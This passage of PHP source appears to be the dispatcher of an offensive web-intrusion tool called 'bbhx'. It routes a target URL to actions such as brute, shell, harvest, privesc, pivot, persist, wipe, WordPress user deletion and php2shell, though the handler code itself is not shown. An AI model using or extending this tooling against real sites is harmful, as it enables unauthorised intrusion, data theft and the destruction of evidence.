if ($url !== '' && !preg_match('#^https?://#i', $url)) $url = 'http://' . $url;
$url .= $opts['path'];
$G['json_ctx']['target'] = $url !== '' ? $url : null;
$h = new Http($url, $opts['timeout'], $opts['ua']);
$action = $opts['action'];

if (!$G['json']) {
    // hybrid: launcher Python (bbhx.py) udah nyetak banner pembuka -> skip di sini
    if (!$interactive && getenv('BBHX_NO_BANNER') === false) fwrite(STDOUT, bbhx_banner(false));
    if ($action !== 'selftest') {
        fwrite(STDOUT, col('  » ', 'R') . col('LANE ', 'ash') . col(strtoupper($opts['lane']), 'toxic')
            . col('  » ', 'R') . col('TARGET ', 'ash') . col($url, 'toxic')
            . col('  » ', 'R') . col('ACTION ', 'ash') . col($action, 'r') . PHP_EOL);
        $net = bbhx_http_summary($G['http']);
        if ($net !== '') fwrite(STDOUT, col('  » ', 'R') . col('NET ', 'ash') . col($net, 'toxic') . PHP_EOL);
    }
}
record('tool', ['name' => 'bbhx', 'version' => BBHX_VERSION]);
// JSON seragam: emit lewat shutdown function supaya exit() awal di dalam command tetap ngeluarin JSON
if ($G['json']) {
    register_shutdown_function(function () { bbhx_json_emit(); });
}

try {
    switch ($action) {
        case 'scan':     cmd_scan($h, $opts); break;
        case 'vuln':     cmd_vuln($h, $opts); break;
        case 'enum':     cmd_enum($h, $opts); break;
        case 'brute':    cmd_brute($h, $opts); break;
        case 'shell':    cmd_shell($h, $opts); break;
        case 'cmd':      cmd_cmd($h, $opts); break;
        case 'panel':    cmd_panel($h, $opts); break;
        case 'info':     cmd_info($h, $opts); break;
        case 'ls':       cmd_ls($h, $opts); break;
        case 'pull':     cmd_pull($h, $opts); break;
        case 'push':     cmd_push($h, $opts); break;
        case 'sql':      cmd_sql($h, $opts); break;
        case 'dump':     cmd_dump($h, $opts); break;
        case 'wpadmin':  cmd_wpadmin($h, $opts); break;
        case 'wpusers':  cmd_wpusers($h, $opts); break;
        case 'wpuserdel': cmd_wpuserdel($h, $opts); break;
        case 'wpplugins': cmd_wpplugins($h, $opts); break;
        case 'wpplugin': cmd_wpplugin($h, $opts); break;
        case 'wpthemes': cmd_wpthemes($h, $opts); break;
        case 'wpposts':  cmd_wpposts($h, $opts); break;
        case 'wppost':   cmd_wppost($h, $opts); break;
        case 'wpconfig': cmd_wpconfig($h, $opts); break;
        case 'wpcli':    cmd_wpcli($h, $opts); break;
        case 'harvest':  cmd_harvest($h, $opts); break;
        case 'privesc':  cmd_privesc($h, $opts); break;
        case 'pivot':    cmd_pivot($h, $opts); break;
        case 'persist':  cmd_persist($h, $opts); break;
        case 'cleanup':  cmd_cleanup_wipe($h, $opts, false); break;
        case 'wipe':     cmd_cleanup_wipe($h, $opts, true); break;
        case 'upgrade':  cmd_upgrade($h, $opts); break;
        case 'ics':      cmd_ics($h, $opts); break;
        case 'hfe':      cmd_hfe($h, $opts); break;
        case 'stack':    cmd_stack($h, $opts); break;
        case 'php2shell': cmd_php2shell($h, $opts); break;
        case 'auto':     cmd_auto($h, $opts); break;
        case 'exploit':  cmd_exploit($h, $opts); break;
        case 'selftest': cmd_selftest(); break;
        default: usage(); exit(1);
    }
} catch (Throwable $e) {
    $fatal = 'fatal: ' . $e->getMessage();
    if ($G['json']) {
        bbhx_json_fail($fatal);
        if ($G['debug']) fwrite(STDERR, $e->getTraceAsString() . PHP_EOL);
        exit(1);
    }
    bad($fatal);
    if ($G['debug']) fwrite(STDERR, $e->getTraceAsString() . PHP_EOL);
    exit(1);
}

if ($G['json']) {
    bbhx_json_emit();
    $doc = bbhx_json_finalize();
    if (empty($doc['ok'])) exit(1); // kontrak JSON: ok=false -> exit 1 (kecuali action sudah exit sendiri)
}
